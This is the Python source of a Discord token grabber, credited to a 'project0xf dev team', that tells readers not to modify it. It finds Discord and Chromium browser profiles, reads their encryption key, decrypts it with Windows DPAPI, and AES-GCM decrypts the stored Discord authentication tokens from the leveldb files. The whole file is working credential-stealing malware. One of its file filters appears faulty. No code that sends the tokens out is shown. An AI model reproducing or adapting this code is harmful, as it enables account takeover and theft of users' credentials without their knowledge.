#Note: Do not change any of this code or the grabber will not work. This grabber is brought to u by the project0xf dev team.

import os
import re
import json
import base64
import win32crypt
from Crypto.Cipher import AES

def get_discord_tokens_complete():
    LOCAL = os.getenv("LOCALAPPDATA")
    ROAMING = os.getenv("APPDATA")
    
    PATHS = {
        'Discord': ROAMING + '\\discord',
        'Discord Canary': ROAMING + '\\discordcanary',
        'Discord PTB': ROAMING + '\\discordptb',
        'Chrome': LOCAL + "\\Google\\Chrome\\User Data",
        'Brave': LOCAL + '\\BraveSoftware\\Brave-Browser\\User Data',
        'Edge': LOCAL + '\\Microsoft\\Edge\\User Data',
    }
    
    def getkey(path):
        try:
            with open(path + "\\Local State", "r") as f:
                return json.loads(f.read())['os_crypt']['encrypted_key']
        except:
            return None
    
    def gettokens(path):
        leveldb_path = path + "\\Local Storage\\leveldb\\"
        tokens = []
        if not os.path.exists(leveldb_path):
            return tokens
        for file in os.listdir(leveldb_path):
            if not file.endswith(".ldb") and file.endswith(".log"):
                continue
            try:
                with open(f"{leveldb_path}{file}", "r", errors="ignore") as f:
                    for line in f.readlines():
                        for values in re.findall(r"dQw4w9WgXcQ:[^.*\['(.*)'\].*$][^\"]*", line):
                            tokens.append(values)
            except:
                continue
        return tokens
    
    def decrypt_token(encrypted_token, key):
        try:
            key = base64.b64decode(key)[5:]
            key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
            encrypted_token = base64.b64decode(encrypted_token.split('dQw4w9WgXcQ:')[1])
            nonce = encrypted_token[3:15]
            ciphertext = encrypted_token[15:]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            decrypted = cipher.decrypt(ciphertext)[:-16].decode()
            return decrypted
        except:
            return None
    
    tokens = []
    for platform, path in PATHS.items():
        if not os.path.exists(path):
            continue
        key = getkey(path)
        if not key:
            continue
        for encrypted_token in gettokens(path):
            token = decrypt_token(encrypted_token, key)
            if token and token not in tokens:
                tokens.append(token)
    
    return tokens